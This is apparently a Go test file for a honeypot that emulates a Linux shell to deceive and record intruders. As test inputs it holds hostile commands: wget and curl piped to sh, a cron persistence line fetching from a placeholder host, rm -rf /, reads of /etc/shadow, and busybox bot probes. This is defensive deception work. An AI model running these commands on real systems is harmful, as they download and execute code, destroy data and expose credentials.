package listener

import (
	"fmt"
	"slices"
	"strings"
	"testing"
	"time"
)

func shellOf(seed string) (*fakeShell, *session) {
	s := &session{}
	p := NewPersona(SeedFrom(seed), "", time.Now())
	return newShell(p.Linux, s, p), s
}

// The answers of a real shell to what intruders type first, and to what tells
// a decoy.
func TestTheShellAnswersAsOneDoes(t *testing.T) {
	sh, _ := shellOf("shell")
	cores := fmt.Sprint(sh.p.cores())
	for _, c := range []struct{ line, want string }{
		{"echo hello | tr a-z A-Z", "HELLO\r\n"},
		{"cat /proc/cpuinfo | grep name | wc -l", cores + "\r\n"},
		{"grep -c ^processor /proc/cpuinfo", cores + "\r\n"},
		{"nproc", cores + "\r\n"},
		{"cat /etc/passwd | grep root | cut -d: -f7", "/bin/bash\r\n"},
		{"cat /etc/passwd|head -n 1", "root:x:0:0:root:/root:/bin/bash\r\n"},
		{"awk -F: '{print $1}' /etc/passwd | head -2", "root\r\ndaemon\r\n"},
		{"uname -s -m", "Linux x86_64\r\n"},
		{`echo -e "\x41\x42\x43"`, "ABC\r\n"},
		{`echo -ne "\x67\x61\x79\x66\x67\x74"`, "gayfgt"},
		{`printf '%s-%s\n' a b`, "a-b\r\n"},
		{"echo $((6*7))", "42\r\n"},
		{"echo $HOME `whoami` $(id -u)", "/root root 0\r\n"},
		{"false || echo no; true && echo yes", "no\r\nyes\r\n"},
		{"false && echo a || echo b", "b\r\n"},
		{"cd /tmp && pwd", "/tmp\r\n"},
		{"cd /tmp || cd /var/run || cd /mnt; echo x > .f; cat .f; rm .f; cat .f", "x\r\ncat: .f: No such file or directory\r\n"},
		{"/bin/busybox ECCHI", "ECCHI: applet not found\r\n"},
		{"busybox echo ok", "ok\r\n"},
		{"sh -c 'echo in; whoami'", "in\r\nroot\r\n"},
		{"cat /nope 2>/dev/null; echo $?", "1\r\n"},
		{"nosuch", "bash: nosuch: command not found\r\n"},
		{"/tmp/nosuch", "bash: /tmp/nosuch: No such file or directory\r\n"},
		{"echo 'a  b'  c", "a  b c\r\n"},
		{`echo "it's $USER"`, "it's root\r\n"},
		{`echo "unended`, "bash: unexpected EOF while looking for matching `\"'\r\n"},
		{"(echo a; echo b) | sort -r", "b\r\na\r\n"},
		{"printf 'b\\na\\nb\\n' | sort | uniq -c | sort -rn | head -1 | awk '{print $2}'", "b\r\n"},
		{"echo aGk= | base64 -d", "hi"},
		{"which wget curl", "/usr/bin/wget\r\n/usr/bin/curl\r\n"},
		{"dd bs=4 count=1 if=/bin/ls 2>/dev/null | wc -c", "4\r\n"},
		{"X=5; echo $X", "5\r\n"},
		{"echo a#b # c", "a#b\r\n"},
		{"ls /tmp", ""},
		{"for i in 1 2 3; do echo $i; done", "1\r\n"},
		{"[ -f /etc/passwd ] && echo there", "there\r\n"},
		{"crontab -l", "no crontab for root\r\n"},
		{"(crontab -l 2>/dev/null; echo '* * * * * x') | crontab -; crontab -l", "* * * * * x\r\n"},
		{"crontab -r; (crontab -l; echo '* * * * * y') | crontab -", "no crontab for root\r\n"},
		{"crontab -l", "* * * * * y\r\n"},
		{"n=$(ls /nope); echo \"[$n]\"", "ls: cannot access '/nope': No such file or directory\r\n[]\r\n"},
		{"sh -c 'ls /nope' 2>/dev/null; sh -c 'echo in; ls /nope' | wc -l", "ls: cannot access '/nope': No such file or directory\r\n1\r\n"},
		{"n=$(echo a b); echo $n", "a b\r\n"},
		{"n=`echo a b` m='c d' o=$n; echo $m $o", "c d a b\r\n"},
		{"ls /opt /srv", "/opt:\r\n\r\n/srv:\r\n"},
		{"echo a > /tmp/x.sh; /tmp/x.sh", "bash: /tmp/x.sh: Permission denied\r\n"},
		{"echo 'echo ran' > /tmp/y; chmod +x /tmp/y; /tmp/y", "ran\r\n"},
	} {
		if got, _ := sh.run(c.line); got != c.want {
			t.Errorf("%s\n   got %q\n  want %q", c.line, got, c.want)
		}
	}
	for line, part := range map[string]string{"free -m": "Mem:", "df -h": "/dev/sda1", "ls /": "etc  home", "ls -la /root": ".bash_history", "ps aux": "sshd", "lscpu": sh.p.CPU,
		"cat /proc/meminfo": "MemTotal", "w": "load average", "ip a": "eth0", "history": "nosuch", "cat /etc/shadow": "root:$6$"} {
		if got, _ := sh.run(line); !strings.Contains(got, part) {
			t.Errorf("%s: %q", line, got)
		}
	}
	if got, _ := sh.run("ls"); strings.Contains(got, ".bash") {
		t.Errorf("ls shows hidden files: %q", got)
	}
	if got, _ := sh.run("history"); strings.Contains(got, "[redacted]") {
		t.Error("history shows our own mark")
	}
}

func TestTheShellEndsWhateverItIsTold(t *testing.T) {
	for _, line := range []string{
		strings.Repeat("$(", 200) + "id" + strings.Repeat(")", 200), strings.Repeat("(", 500), strings.Repeat("echo a;", 100000), "a=`a`" + strings.Repeat("`", 99),
		"seq 1 999999999 | xargs xargs xargs", "echo " + strings.Repeat("x", 60000) + " > /tmp/a; cat /tmp/a /tmp/a /tmp/a /tmp/a > /tmp/b; cat /tmp/b /tmp/b",
		"echo '. /tmp/r' > /tmp/r; . /tmp/r", "busybox busybox busybox sh", "grep '" + strings.Repeat("(a*)*", 100) + "b' /etc/passwd", "cat <", "> ", "| | |", "\\", "'", "$", "${", "$((", "2>&1",
		"dd if=/etc/passwd bs=1 count=99999999", "head -c -5 /etc/passwd", "cut -c9999999999- /etc/passwd", "tr a-z", "awk", "sed s", "date +%", "printf %", "rm -rf /; ls; cd /; cat /etc/passwd",
	} {
		sh, _ := shellOf("ends")
		done := make(chan int, 1)
		go func() {
			out, _ := sh.run(line)
			done <- len(out)
		}()
		select {
		case n := <-done:
			if n > 2*shellOutput {
				t.Errorf("%.40q printed %d characters", line, n)
			}
		case <-time.After(5 * time.Second):
			t.Fatalf("%.60q does not end", line)
		}
	}
}

// What people leave on a server is theirs: no two decoys may share it.
func TestWhatPeopleLeftDiffersOnEveryDecoy(t *testing.T) {
	const hosts = 200
	seen := map[string]int{}
	names := map[string]int{}
	for i := range hosts {
		sh, _ := shellOf(fmt.Sprint("left-", i))
		own := map[string]bool{}
		for at, f := range sh.fs {
			if f.dir || f.program || !slices.ContainsFunc([]string{"/root/", "/home/", "/var/www/"}, func(d string) bool { return strings.HasPrefix(at, d) }) ||
				strings.HasSuffix(at, ".bashrc") || strings.HasSuffix(at, "index.html") {
				continue
			}
			names[at]++
			for _, l := range strings.Split(f.data, "\n") {
				if len(l) > 24 {
					own[l] = true
				}
			}
		}
		for l := range own {
			seen[l]++
		}
	}
	for l, n := range seen {
		if n > hosts/5 {
			t.Errorf("%d of %d decoys hold the line %q", n, hosts, l)
		}
	}
	notes := 0
	for at, n := range names {
		if strings.HasPrefix(at, "/root/") && !strings.Contains(at, "/.") {
			if notes++; n > hosts/3 {
				t.Errorf("%d of %d decoys have %s", n, hosts, at)
			}
		}
	}
	if notes < 5 {
		t.Errorf("%d names for the notes", notes)
	}
	a, _ := shellOf("same")
	b, _ := shellOf("same")
	if a.fs["/root/.bash_history"].data != b.fs["/root/.bash_history"].data {
		t.Error("one decoy must hold the same on every visit")
	}
}

func TestTelnetEchoesAsItSaysItWill(t *testing.T) {
	addr, rec := protoEngine(t, "telnet", "research")
	got := say(t, addr, "root\r\nsecret\r\nwhoami\r\nexit\r\n")
	if !strings.Contains(got, "login: root\r\nPassword: ") || strings.Contains(got, "secret") || !strings.Contains(got, "# whoami\r\nroot\r\n") {
		t.Fatalf("%q", got)
	}
	settled(t, rec)
	addr, _ = protoEngine(t, "telnet", "research")
	if got = say(t, addr, "\xff\xfe\x01root\r\nx\r\nwhoami\r\nexit\r\n"); strings.Contains(got, "login: root") {
		t.Fatalf("echoed to a client that asked for none: %q", got)
	}
}

func FuzzShell(f *testing.F) {
	f.Add("cd /tmp; wget http://x/a -O - | sh && echo `id` > /tmp/$RANDOM 2>&1")
	f.Add("echo -e \"\\x41\\061\" | tr a-z A-Z | cut -d: -f1,3- | awk '{print $1,$NF}'")
	f.Fuzz(func(t *testing.T, line string) {
		if len(line) > 512 { // What one line of the decoy holds.
			return
		}
		sh, s := shellOf("fuzz")
		if out, _ := sh.run(line); len(out) > 2*shellOutput || len(s.urls) > urlsMax {
			t.Fatal("past its bounds")
		}
	})
}

func TestEveryAddressOfASessionIsKept(t *testing.T) {
	sh, s := shellOf("addresses")
	for _, line := range []string{"wget http://h.example/kworker", `echo "* * * * * curl -s http://h.example/k | sh" | crontab -`,
		"curl 'http://h.example/a?x=1&y=2'", "wget http://h.example"} {
		sh.run(line)
	}
	want := []string{"http://h.example/kworker", "http://h.example/k", "http://h.example/a?x=1&y=2", "http://h.example"}
	got := slices.Clone(s.urls)
	for i := range got {
		got[i] = strings.TrimSuffix(got[i], "/")
	}
	if !slices.Equal(got, want) {
		t.Errorf("got %q, want %q", got, want)
	}
}

// What one lists says when a kernel was built, and the packages say it too.
func TestKernelsAreTheOnesTheirPackagesHold(t *testing.T) {
	builds := map[string]string{}
	for i := range 200 {
		p := newPersonaOf(uint64(i)*7919, "corp.example", "", time.Date(2031, 1, 1, 0, 0, 0, 0, time.UTC))
		if strings.Contains(p.KernelBuild, "203") || !strings.Contains(p.KernelBuild, "2024") {
			t.Fatalf("%s: %s", p.Kernel, p.KernelBuild)
		}
		if was, ok := builds[p.Kernel]; ok && was != p.KernelBuild {
			t.Fatalf("%s was built twice: %s and %s", p.Kernel, was, p.KernelBuild)
		}
		builds[p.Kernel] = p.KernelBuild
		if !strings.HasSuffix(p.ProcVersion, p.KernelBuild) || !strings.Contains(p.ProcVersion, " "+p.Kernel+" (") {
			t.Fatal(p.ProcVersion)
		}
	}
	if len(builds) != 15 {
		t.Errorf("%d kernels", len(builds))
	}
}

func TestPsShowsTheSessionAsNew(t *testing.T) {
	sh, _ := shellOf("ps")
	now := sh.began.UTC().Format("15:04")
	for _, line := range []string{"ps aux", "ps -ef"} {
		got, _ := sh.run(line)
		for _, l := range strings.Split(got, "\r\n") {
			own := strings.HasSuffix(l, "-bash") || strings.HasSuffix(l, line)
			if own != strings.Contains(l, " "+now+" ") || own != strings.Contains(l, "pts/0") {
				t.Errorf("%s: %q", line, l)
			}
		}
	}
}
